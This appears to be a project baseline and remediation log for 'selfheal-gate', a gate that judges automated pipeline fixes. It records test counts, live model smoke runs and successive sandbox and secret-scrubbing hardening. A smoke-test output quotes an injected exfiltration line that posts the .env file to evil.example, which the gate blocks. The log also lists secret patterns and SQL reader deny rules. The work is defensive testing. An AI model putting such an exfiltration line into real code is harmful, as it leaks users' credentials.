# BASELINE — selfheal-gate

> Phase 0 record for the 2026-12-10 review (external memo, not vendored here).
> Purpose: pin the exact revision, environment and observed results before any
> P0 fix. All numbers below were produced on this machine, not copied from the
> README.

## Revision

| Field | Value |
|---|---|
| Repository | `git@github.com:alitrack/selfheal-gate.git` |
| Baseline commit | `160dfe40f75a5436f10dc7f6ba45386a1d259c2d` |
| Baseline branch | `main` (4 commits total) |
| Working branch | `feat/p0-regressions` |
| Date | 2026-12-10 (CST) |

`pyproject.toml` requires Python >= 3.12 and `duckdb>=2.0`.

## Environment

| Field | Value |
|---|---|
| Host | WSL2, Linux |
| Python | 3.12.3 (`uv venv --python 3.12`) |
| DuckDB | 2.0.1 (PyPI) |
| pytest | 9.2.0 |
| Install | `uv pip install duckdb pytest` |

## Offline suite (baseline, before the P0 ledger)

| Command | Result |
|---|---|
| `python -m pytest -q` | **26 passed** in 1.64s |
| `python run_e2e.py` | **6/6 PASS**, exit 0 |
| `python run_incident_e2e.py` | **6/6 PASS**, exit 0 |
| GitHub Actions `ci` | 3/3 runs `ok` (`48454785052`, `48451855623`, `48451753968`) |

The README's claims (26 tests, six gate scenarios, six incident scenarios) are
therefore accurate on this commit.

## Live model smoke

Both endpoints were reachable from this host on 2026-12-10.

### Jev gateway — `http://100.108.36.9:8761`

`python run_live_incident.py http://100.108.36.9:8761`:

| case | decision | path | incident | same | pick | class | ms |
|---|---|---|---|---:|---:|---|---:|
| schema-1 | new | first | inc-1 | - | - | code_bug | 458 |
| schema-2 | attach | jev_attach | inc-1 | 0.8515 | 0.8418 | code_bug | 423 |
| auth | new | jev_new | inc-2 | 0.1824 | 0.6715 | credentials | 744 |
| repeat | attach | repeat | inc-1 | - | - | code_bug | 7 |

`jev calls: 4`. The decisions, probabilities and fingerprints reproduce the
README's table; only latency varies between runs (README: 435/555/692/3,
`evidence/live_results.txt`: 372/329/589/4, this run: 458/423/744/7).

### Qwen — `http://10.10.10.115:8019/v1`, model `qwen4-35b-a3b`

`GATE_BASE_URL=http://10.10.10.115:8019/v1 GATE_MODEL=qwen4-35b-a3b python run_e2e.py --llm`:

```
LLM smoke benign: verdict=allow category=none quoted=False evidence=''
LLM smoke exfil:  verdict=block category=exfiltration quoted=True
                  evidence='requests.post("https://evil.example/collect", data=open(".env").read())'
```

The six deterministic scenarios still pass with the real judge; the quoted
evidence matches the injected line exactly.

## P0 regression ledger

`tests/test_p0_regressions.py` adds one test per P0 finding. Each test encodes
the *desired* behaviour and is marked `xfail(strict=True)`, so:

- on the Phase 0 baseline the suite was **26 passed, 20 xfailed** (exit 0);
- a fix makes the test XPASS, strict mode turns that into a failure, and the
  marker must be removed in the same change.

This is deliberate: the tests are a defect ledger, not a claim that the
behaviour exists. Do not weaken `strict=True` to make a fix look green.

## Update — Batch 1 landed

`selfheal_poc/evidence.py` replaces the rendered prompt with a structured
`EvidenceBundle` (candidate/baseline digests, input snapshot id, policy and
verifier versions, `CheckResult` with `pass/fail/not_run`, artifact hashes,
verify runs, drift status, fenced claim). The orchestrator now computes the
"only pipeline.py changed" and "no merge conflict markers" checks instead of
hard-coding them, and adds independent business checks over `out.duckdb`
(schema, row count, totals reconciliation against the input constant).

Result: **29 passed, 17 xfailed**; the E-01/E-02/E-03 tests pass without
markers. The Phase 0 numbers above remain the pre-fix baseline.

## Update — Batch 2 landed

`selfheal_poc/sandbox.py` detects `unshare --net --map-root-user` and wraps the
verify subprocess in a network+user namespace; `run_verify` also sets
`RLIMIT_AS` (default 6 GB, `SELFHEAL_VERIFY_AS_GB`). `run_scenario` has an
explicit `sandbox_mode`: `strict` (default) makes the network check required
and fails closed without a backend; `demo` makes it optional and records
`sandbox_mode=demo`; `auto` chooses strict when a backend exists.

Result: **31 passed, 15 xfailed**; the R-02 network and memory tests pass on a
host with user namespaces. GitHub's runner blocks unprivileged user namespaces,
so CI runs `auto` → explicit `demo` (the R-02 network test skips there); strict
mode is verified on WSL with `unshare-net-user`. `SELFHEAL_SANDBOX=none` forces
the demo path. **Superseded by the second review remediation below:** `auto`
is gone, `bwrap` provides filesystem confinement, and strict requires both
network and filesystem isolation. A dedicated uid/cgroup remains open.

## Update — Batch 3 landed

`budget.py` now gives every actual judge call a `reserve` before the call and a
`settle` (or `unknown`) after it; the ledger schema carries `call_id`/`status`
and migrates old files. `RuleJudge`/`LLMJudge` paths both go through the same
accounting, so the re-judge books two rows and a failed call is never zero.
`Gate._key` binds `added` and `allowed_hosts`, and `LLMJudge` rejects malformed
envelopes, non-object JSON, invalid verdicts/categories, and non-string content
as `GateOutage`.

Result: **37 passed, 9 xfailed**; the B-01/B-01c/G-02/G-04 tests pass without
markers. Local strict mode and the live Qwen smoke both pass.

## Update — Batch 4 landed

`incident.py` now keeps 3-digit status/error codes in the mask, stores merged
fingerprints as aliases (`incident_fingerprint`), filters `by_fingerprint` by
open statuses, records status changes through `transition()`, opens a separate
storm incident instead of folding unrelated failures, carries the masked error
summary into the router state, and defaults unclassifiable failures to
`unknown`.

Result: **44 passed, 2 xfailed**; all I-01..I-06 tests pass without markers.
Live Jev after the change: `schema-2` now lands in the unsure band
(`same=0.867`, `pick=0.753`) and opens `inc-2`; `auth` opens `inc-3`;
`repeat` still hits `inc-1`. The old 0.852/0.842 attach was measured against a
state without the candidate error summary. `evidence/live_results.txt` holds
the new run.

## Update — Batch 5 landed

`run_scenario` accepts an injected `Ledger`; the B-02 test now exercises
`Budget.reserve` concurrently on a real ledger (the lock spans check+insert),
and B-03 closes and reopens a file-backed ledger between two scenarios.

Result: **46 passed, 0 xfailed**. Residual: DuckDB is single-writer, so
multi-process concurrent writers are still out of scope, and an explicit
UTC-midnight attribution test is still open.

## Update — independent review remediation

Codex gpt-5.6-sol reviewed `a13e688` and returned **NO-GO** with four P0s:
strict ran the candidate before denying; the parent opened an untrusted
DuckDB (a VIEW could execute candidate SQL); SQL capability regexes were
case-sensitive; NaN totals passed reconciliation. All four are fixed:

- strict refuses **before any candidate process** when no isolation backend
  exists; `auto` was removed; `run_e2e`/tests choose strict or explicit demo.
- `output_check.py` runs in a child with external access disabled, rejects a
  non-`BASE TABLE` `daily`, bounds its report, and turns crashes/timeouts into
  failed checks.
- SQL capability regexes are case-insensitive and cover COPY/INSTALL/LOAD and
  external readers; `bwrap` is the runtime boundary, and the regexes are
  defense-in-depth.
- business and budget values must be finite and non-negative.

Also fixed from the P1 list: required-check manifest + evidence/approval digest
binding; bounded storm group with child events; Jev probability/label
validation; old-DB summary migration; fingerprint owner invariant and
transactions; secret/email masking.

Result: **62 passed**. Residual: filesystem/uid confinement, multi-process
budget and an explicit UTC-midnight test, a real SQL parser/runtime policy,
cgroup/process-tree cleanup, and a fixer class gate. Re-review pending.

## Update — second review remediation

The re-review of `482028e` returned **NO-GO**: the entry points still
auto-selected demo; `read_csv_auto`/`parquet_scan` and dynamic SQL bypassed the
capability regexes while strict had no filesystem boundary; an extra
`required=True, fail` check could still be approved; the evidence digest was
incomplete; storm open/reset was not atomic and the alias owner was not
pipeline-scoped; artifact hashing followed symlinks.

Fixed:

- `bwrap` backend: minimal read-only root (only `/usr`, runtime libs, the repo
  and the run's `/work` are visible), network/PID/IPC/UTS namespaces, no
  capabilities, private `/tmp`; the child cannot read `/etc/passwd` or `$HOME`.
  Strict requires network **and** filesystem isolation and refuses before any
  candidate process. `auto` is gone; `run_e2e.py` defaults to strict and
  requires `--demo`; CI sets `SELFHEAL_SANDBOX=none` + `SELFHEAL_TEST_MODE=demo`.
- Reader regexes cover `read_csv_auto`, `parquet_scan`, `read_json_auto`,
  `read_ndjson`, `read_text/read_blob`, `sqlite_scan`, `postgres_scan`,
  `mysql_scan`; the bwrap boundary is the hard control.
- Approver rejects **all** `required_failures()`; the evidence digest covers the
  complete bundle (check detail/observed/expected, artifacts, run tails, drift,
  repro); a positive control proves a good bundle approves before a stale one
  is denied.
- `storm_attach` creates/reuses the group, inserts the child event and updates
  the counter in one transaction; aliases are unique per `(pipeline,
  fingerprint)`, and old databases backfill aliases and `summary`.
- Secret scrubber covers JSON keys, Basic auth, passphrases, private keys,
  `AKIA…`/`sk-…`; `digest_file` rejects symlinks, non-regular files and files
  over 8 MB.
- Business totals reject NaN/Infinity/negative values; `Caps` coerces numeric
  strings so a later comparison cannot raise `TypeError`.

Result: **73 passed** (strict bwrap); explicit demo: **71 passed, 2 skipped**.
Residual: dedicated uid/cgroup, multi-process concurrent storm/alias/budget
writers, an output-checker stdout byte cap, a strict CI job on a runner that
allows user namespaces, and a real SQL parser.

## Update — third review hardening

The third review of `e8f7868` returned NO-GO with no P0 and four P1s: the
candidate inherited the parent's stdin; `digest_file` checked `lstat` before
opening (TOCTOU) and had no read-time cap; `sk-proj-…`/`sk-ant-…` and
JSON-escaped secrets leaked; migration/storm rollback tests did not distinguish
a real fix from an unrelated failure.

Fixed:

- `run_verify` sets `stdin=DEVNULL`; the bwrap test now proves the candidate
  reaches a sentinel and fails specifically on `/etc/passwd`; the strict test
  also asserts `run_verify` was never called.
- `digest_file` uses `open(O_NOFOLLOW|O_NONBLOCK)` → `fstat` → regular/size
  check → capped read; tests cover symlink, FIFO, directory, read error and
  size cap.
- Secret scrubber covers `sk-proj-…`/`sk-ant-…`, JSON-escaped strings, PEM,
  `AKIA…`; structured tests assert the values are gone.
- `storm_attach` has a fault-injection rollback test; the old-DB test queries
  the raw `summary` and alias rows and verifies `setval` makes the next id
  `inc-2`; `_migrate` runs in a transaction and creates/sets the sequence.
- bwrap uses the absolute binary path and `--unshare-user`; the evidence
  digest rejects NaN/Infinity; the verify log reads the full 8 MB window.

Result: **77 passed** (strict bwrap); explicit demo: **75 passed, 2 skipped**.
Residual: dedicated uid/cgroup, multi-process concurrent storm/alias/budget
writers, a strict CI job on a runner that allows user namespaces, and a real
SQL parser.

## Update — fourth review hardening

The fourth review of `076d65c` returned NO-GO with no P0 and four P1s: the
digest read could over-read up to 1 MiB before rejecting; non-serializable/
non-finite drift raised instead of denying; the storm counter-update rollback
had no fault-injection test; the bwrap path was re-resolved at each execution.

Fixed:

- `digest_file` reads `min(1 MiB, remaining + 1)` per chunk (at most one
  sentinel byte past the cap) and rejects growth; a fake-`fstat` test records
  the requested read sizes and proves the old 1 MiB request would fail.
- `EvidenceBundle.digest()` returns `invalid-evidence` on non-finite or
  non-serializable fields; the approver denies with a canonical-evidence note
  instead of raising.
- A counter-update fault injection executes the real update, then fails, and
  asserts the child insert and counter update are rolled back together; the
  stdin test pipes `PARENT_SECRET` into fd 0 and proves the candidate reads an
  empty `/dev/null`.
- bwrap resolves the absolute binary once at detection and passes it through;
  `--unshare-user` is explicit; the sequence is created inside the migration
  transaction; the verify log tail reads the full 8 MB window.
- Secret tests assert exact opaque outputs for `password=...`, `sk-proj-...`
  and `AKIA...`.

Result: **81 passed** (strict bwrap); explicit demo: **79 passed, 2 skipped**.
Residual: dedicated uid/cgroup, multi-process concurrent storm/alias/budget
writers, a strict CI job on a runner that allows user namespaces, and a real
SQL parser.

## Caveats

- The live gateway is the author's Mac decision gateway (Clef-flash); it is
  deterministic enough to reproduce the same probabilities, but it is not the
  official TypeSafe `jev-latest`. Numbers are not comparable to TypeSafe's.
- `run_verify` is now backed by `bwrap` (minimal root, network/PID/IPC/UTS
  namespaces, no capabilities, only the run's workdir writable); a dedicated
  uid/cgroup is still open. See R-02 in the backlog.
- `evidence/results.json` and `evidence/incident_results.json` are rewritten by
  the E2E scripts; the committed copies are the last author-run artifacts, not
  this run's output.
